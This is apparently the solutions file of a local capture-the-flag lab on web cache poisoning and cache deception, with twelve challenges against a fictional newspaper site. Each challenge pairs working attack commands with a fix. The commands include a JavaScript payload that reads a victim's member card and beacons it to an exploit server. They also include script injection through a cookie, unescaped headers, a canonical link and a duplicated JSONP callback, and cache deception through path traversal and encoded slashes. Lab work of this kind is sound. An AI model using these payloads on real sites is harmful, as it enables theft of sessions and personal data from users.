# Solutions · Web cache poisoning and deception (Late Edition)

Spoilers. Flags are random for every new container, so this file shows the requests that get
each one. `tests/solve.py` does the same.

Late Edition: `http://127.0.0.1:8520` · Exploit server: `http://localhost:8521` · The Reader: `http://127.0.0.1:8522`

Run this once. It moves to a scratch folder and defines the helpers.

```bash
B=http://127.0.0.1:8520; E=http://localhost:8521; R=http://127.0.0.1:8522
cd "$(mktemp -d)"
flag() { grep -o 'FLAG{[^}]*}' | sort -u; }
log() { curl -s "$E/_/state.json"; }
wipe() { curl -s -o /dev/null "$E/_/clear" -d ''; }
keep() { curl -s -o /dev/null "$E/_/save" -d "path=$1" --data-urlencode "body@$2" --data-urlencode "headers=Content-Type: ${3:-text/html}"; }
ask() { curl -s -o /dev/null "$E/_/deliver" -d "victim=$1" -d "path=${2:-/blank}"; sleep 9; }
THIEF="fetch('/members/card').then(r=>r.text()).then(t=>navigator.sendBeacon('$E/c',t))"
printf '%s' "$THIEF" > thief.js
printf 'nothing' > blank.html
keep /blank blank.html
```

`keep PATH FILE [TYPE]` stores a file on the exploit server. `ask WHO [PATH]` asks a reader
to open what they open and waits for the visit. `log` prints what reached the exploit server,
`wipe` empties it and `flag` keeps the flags of whatever is piped into it. `thief.js` reads the
reader's card of whoever runs it and sends it to the exploit server.

Every loop below attacks first and checks afterwards. The first request after a copy expires
becomes the copy, so a check that came first would put the clean page back.

| # | Challenge | The mistake | What gets it |
|---|-----------|-------------|--------------|
| 1 | Thursday's front page | private pages kept, and no session in the key | asking after the night desk |
| 2 | Where the script comes from | `X-Forwarded-Host` moves a script and is not in the key | a script of mine at the same path |
| 3 | A page that ends like a file | files are kept by their ending | `/account/x.css` |
| 4 | Your edition | a cookie written into a script | `</script><script>…` in the cookie |
| 5 | From the newsletter | only `page` is in the key | a tag in `utm_content` |
| 6 | Is the paper up? | errors are kept | `X-HTTP-Method-Override` |
| 7 | The old site | redirects are kept | two headers on the crossword's script |
| 8 | A copy for every browser | `Vary: User-Agent` hides the poison, not the bug | Pilar's own `User-Agent` |
| 9 | High water | the cache reads the first `callback`, PHP the last | the parameter twice |
| 10 | An old bookmark | the key is the tidy path, the page prints the raw one | `/<tag>/../archive/1998` |
| 11 | The editor's desk | the cache decodes `%2f`, the newsroom does not | `..%2f..%2fstatic/` |
| 12 | A pass in a header | the Reader's script builds an address from the page's | `?issue=../me/x.css` |

---

## 1 · Thursday's front page

```bash
curl -s "$B/robots.txt"
for i in $(seq 1 12); do curl -s -i "$B/proofs/today" | grep -o 'HTTP/1.1 [0-9]*\|X-Cache-Status: [A-Z]*\|FLAG{[^}]*}' | tr '\n' ' '; echo; sleep 4; done
```

Most of the time the answer is a 303 marked `MISS` or `EXPIRED`: it was printed for me, and
I am sent to the newsroom's sign-in. Every three quarters of a minute the night desk opens the proofs, signed
in. The cache keeps that answer for twenty seconds under a key that is only the address, and
whoever asks in those twenty seconds is handed it: `200 HIT`. The newsroom marks the page
`private, no-store`, and the rule for `/proofs/` tells nginx to ignore that.

**Fix:** remove `proxy_ignore_headers` and let the application say what is private. A page
that depends on who asks is not for a shared cache.

## 2 · Where the script comes from

```bash
curl -s "$B/?cb=$RANDOM" -H 'X-Forwarded-Host: zqx.example' | grep -o '<script src="[^"]*"'
keep /assets/js/edition.js thief.js text/javascript
until curl -s -o /dev/null "$B/" -H 'X-Forwarded-Host: localhost:8521'; curl -s "$B/" | grep -q 'localhost:8521'; do sleep 2; done
wipe; ask ines
log | flag
```

The front page loads `//HOST/assets/js/edition.js`, and takes the host from `X-Forwarded-Host`
when there is one. The key is the scheme, the host and the address: the header is not in it.
Once my request becomes the copy, Inés is handed a front page whose script comes from the
exploit server. It runs on the paper's origin with her session, reads her card and sends it.

**Fix:** the newsroom should not believe `X-Forwarded-Host` from a reader. The cache can
remove it (`proxy_set_header X-Forwarded-Host "";`), or put it in the key.

## 3 · A page that ends like a file

```bash
N=zz$RANDOM
cat > marta.html <<END
<script>location = '$B/account/$N.css'</script>
END
keep /marta marta.html
ask marta /marta
curl -s "$B/account/$N.css" | flag
```

Anything that ends in `.css`, `.js`, `.png` and so on is a file for the cache, kept for a
minute whatever the newsroom says about it. For the newsroom everything under `/account/` is
the account page. Marta opens `/account/zz123.css`, gets her own account, and the cache keeps
it under an address I can ask for with no session at all.

**Fix:** an address the application does not know is a 404. And files are kept by folder,
never by ending.

## 4 · Your edition

```bash
curl -s "$B/weather?cb=$RANDOM" -H 'Cookie: edition=x"y' | grep 'var EDITION'
C='edition=%3C%2Fscript%3E%3Cscript%3Efetch(%60%2Fmembers%2Fcard%60).then(r%3D%3Er.text()).then(t%3D%3Enavigator.sendBeacon(%60http%3A%2F%2Flocalhost%3A8521%2Fc%60%2Ct))%3C%2Fscript%3E'
until curl -s -o /dev/null "$B/weather" -H "Cookie: $C"; curl -s "$B/weather" | grep -q sendBeacon; do sleep 2; done
wipe; ask jonas
log | flag
```

The weather page writes the `edition` cookie into a script: `var EDITION = "…";`. Quotes get
a backslash, so the string holds. The script block does not: `</script>` ends it, and a new
one starts. PHP decodes `%XX` in a cookie, and the code uses backticks, which nobody
escapes. Cookies are not part of the key.

**Fix:** `json_encode` with `JSON_HEX_TAG` for anything written into a script. And a page that
depends on a cookie either has the cookie in its key or is not kept.

## 5 · From the newsletter

```bash
curl -s "$B/section/coast?page=1&utm_source=zqx" | grep canonical
until curl -s -o /dev/null "$B/section/coast?utm_content=\"><script>$THIEF</script>"; curl -s "$B/section/coast" | grep -q sendBeacon; do sleep 2; done
wipe; ask olalla
log | flag
```

A section is kept under its path and its `page` number, nothing else, so that the tracking
parameters of the newsletter do not make a copy each. The page prints the whole address it
was asked for into `<link rel="canonical">`, unescaped. A browser would send `%22%3E`. curl
sends `">`, and the copy is kept as it was printed. `?cb=` is not in the key either: on this
section there is no private address to practise on.

**Fix:** escape the address like any other input. And if a parameter does not count for the
key, the application should not see it: remove it at the cache.

## 6 · Is the paper up?

```bash
until curl -s -o /dev/null "$B/classifieds" -H 'X-HTTP-Method-Override: DELETE'; [ "$(curl -s -o /dev/null -w '%{http_code}' "$B/classifieds")" = 405 ]; do sleep 2; done
curl -s -o /dev/null "$B/status"; sleep 4
curl -s "$B/status" | flag
```

The newsroom lets a header say which method was meant, and the classifieds only answer to
GET: with the header the answer is a 405. For this one page the cache keeps whatever comes
back (`proxy_cache_valid any`), so for fifteen seconds the classifieds page is that error for
every reader, the monitor included. A header with a forbidden byte
(`-H "$(printf 'X-A: a\001b')"`) or one of nine thousand characters does the same with a 400.

**Fix:** keep the answers you mean to keep: `proxy_cache_valid 200`. And the method override
belongs to POST requests, if it belongs anywhere.

## 7 · The old site

```bash
curl -s -o /dev/null -D- "$B/puzzle/?cb=$RANDOM" -H 'X-Forwarded-Proto: https' -H 'X-Forwarded-Host: zqx.example' | grep -i '^location'
keep /puzzle/assets/crossword.js thief.js text/javascript
until curl -s -o /dev/null "$B/puzzle/assets/crossword.js" -H 'X-Forwarded-Proto: https' -H 'X-Forwarded-Host: localhost:8521'; [ "$(curl -s -o /dev/null -w '%{http_code}' "$B/puzzle/assets/crossword.js")" = 301 ]; do sleep 2; done
wipe; ask bruno
log | flag
```

The crossword pages send anybody who arrived over https back to http, on the host they are
told: one header makes the redirect, the other chooses where it goes. The rule for `/puzzle/`
keeps 301s. Redirecting the page would only send Bruno away. Redirecting the page's script
leaves the page where it is and makes it run mine.

**Fix:** redirects built from request headers are not for a cache. And see challenge 2.

## 8 · A copy for every browser

```bash
curl -s -o /dev/null "$B/letters" -d name=A -d town=B -d text=C --data-urlencode "picture=$E/pic.png"
wipe; UA=
until [ -n "$UA" ]; do ask pilar; UA=$(log | grep -o '"uri":"/pic.png","headers":{[^}]*' | grep -o '"User-Agent":"[^"]*"' | head -1 | cut -d'"' -f4); done
echo "$UA"
keep /l.js thief.js text/javascript
until curl -s -o /dev/null "$B/letters" -A "$UA" -H "X-Forwarded-Prefix: \"><script src=$E/l.js></script><i x=\""; curl -s "$B/letters" -A "$UA" | grep -q l.js; do sleep 2; done
wipe; ask pilar
log | flag
```

`X-Forwarded-Prefix` is printed into the `action` of the form, unescaped, and is not in the
key. But the page says `Vary: User-Agent`, so the copy I poison is only handed to browsers
that send my `User-Agent`. A letter can carry a picture by its address: Pilar's browser asks
the exploit server for it and says who it is. With her `User-Agent` on my request, the copy I
poison is hers.

**Fix:** as in challenge 2. `Vary` narrows who gets the poison. It does not remove it.

## 9 · High water

```bash
curl -s "$B/js/tides.js?callback=zqx" | cut -c1-40
until curl -s -o /dev/null -G "$B/js/tides.js?callback=showTides" --data-urlencode "callback=$THIEF;showTides"; curl -s "$B/js/tides.js?callback=showTides" | grep -q sendBeacon; do sleep 2; done
wipe; ask xoan
log | flag
```

The tide table is JSONP, and the callback is part of the key: a copy with my callback is
kept for my callback only. Sent twice, nginx's `$arg_callback` is the first value and PHP's
`$_GET['callback']` is the last. So the copy kept for `showTides`, the one the tides page asks
for, starts with my code and still ends by calling `showTides`.

**Fix:** a callback is a name: letters, digits, dots. And the key should be the query as it
was sent, not one parameter picked out of it.

## 10 · An old bookmark

```bash
curl -s -o /dev/null -D- --path-as-is "$B/zqx<b>1" | grep -i x-cache
curl -s -D- "$B/zqx%3Cb%3E1" | grep -i 'x-cache\|zqx<b>'
keep /n.js thief.js text/javascript
until curl -s -o /dev/null --path-as-is "$B/<script/src=//localhost:8521/n.js></script>/../../../../../archive/1998"; curl -s "$B/archive/1998" | grep -q n.js; do sleep 2; done
wipe; ask anxo
log | flag
```

A missing page prints the address as it was written. A browser writes `<` as `%3C`, so on
its own that is nothing. But missing pages are kept, under a key made of the tidy path:
decoded, with `/../` resolved. My address is a script tag followed by five `/..`, one for
each folder the tag opened (`//` counts once), and then `/archive/1998`. For the cache it is
Anxo's bookmark. For the newsroom it is a page that does not exist, printed as written.

**Fix:** escape the address in the 404 page. And key on the address as it was sent
(`$request_uri`) if that is what the application answers to.

## 11 · The editor's desk

```bash
curl -s -o /dev/null -D- "$B/newsroom/desk/x.css" | grep -ci x-cache
N=zz$RANDOM
cat > rosalia.html <<END
<script>location = '$B/newsroom/desk/..%2f..%2fstatic/$N'</script>
END
keep /rosalia rosalia.html
ask rosalia /rosalia
curl -s "$B/static/$N" | flag
```

Nothing under `/newsroom/` is kept, not even something that ends like a file: the first line
prints 0. nginx decides that on the address after decoding it, and for nginx
`/newsroom/desk/..%2f..%2fstatic/zz1` is `/static/zz1`: a file, kept for a minute. It passes
the address on as it was written, and the newsroom, which never decodes a slash, sees
something under `/newsroom/desk/`: the desk. A browser leaves `%2f` alone, so a link is enough.

**Fix:** the two sides must read the address the same way. Reject encoded slashes at the
cache, or let the application answer 404 to anything it does not know.

## 12 · A pass in a header

```bash
curl -s -o /dev/null -w '%{http_code}\n' "$R/api/me/x.css"
N=zz$RANDOM
cat > carme.html <<END
<script>location = '$R/read?issue=../me/$N.css'</script>
END
keep /carme carme.html
ask carme /carme
curl -s "$R/api/me/$N.css" | flag
```

The Reader has no cookies: the pass is in the browser's storage and `reader.js` sends it in
`X-Reader-Pass`. A link to `/api/me/x.css` gets a 401, because a link carries no header. But
`reader.js` asks for `/api/issues/` plus whatever `?issue=` says, and Carme's browser turns
`/api/issues/../me/zz1.css` into `/api/me/zz1.css` before sending it, with her pass. `/api/me`
answers with her whole profile whatever follows it, and the Reader keeps anything that ends
like a file.

**Fix:** `encodeURIComponent` on anything that goes into a path. The API answers 404 to
fields it does not have. And again: files are kept by folder, not by ending.
